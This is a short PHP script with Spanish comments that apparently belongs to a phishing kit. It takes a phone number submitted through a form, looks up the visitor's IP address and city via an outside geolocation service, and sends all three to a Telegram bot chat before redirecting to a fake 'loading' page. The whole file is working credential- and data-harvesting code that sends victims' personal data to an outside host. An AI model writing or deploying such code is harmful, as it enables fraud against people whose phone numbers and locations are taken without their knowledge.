<?php
session_start(); // Inicia la sesión
include('config.php');

if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $telefono = $_POST['tele'];

    // Guardar el número de teléfono en la sesión
    $_SESSION['telefono'] = $telefono;

    // Obtener la IP del usuario
    $ip = $_SERVER['REMOTE_ADDR'];

    // Obtener la ciudad basada en la IP
    $locationData = json_decode(file_get_contents("http://ip-api.com/json/$ip"));
    $city = $locationData->city ?? 'Desconocida'; // Manejo de errores si no se encuentra la ciudad

    // Mensaje a enviar
    $message = "🚀Nuevo recibido Telefono🚀\n\n";
    $message .= "📱Número de teléfono: $telefono\n";
    $message .= "🌐IP: $ip\n";
    $message .= "🌎Ciudad: $city";
    
    // URL de la API de Telegram
    $url = "https://api.telegram.org/bot$botToken/sendMessage?chat_id=$chatId&text=" . urlencode($message);

    // Enviar el mensaje
    file_get_contents($url);

    // Redirigir a otra página
    header("Location: cargando.html");
    exit(); // Asegúrate de llamar a exit() después de header()
}
?>
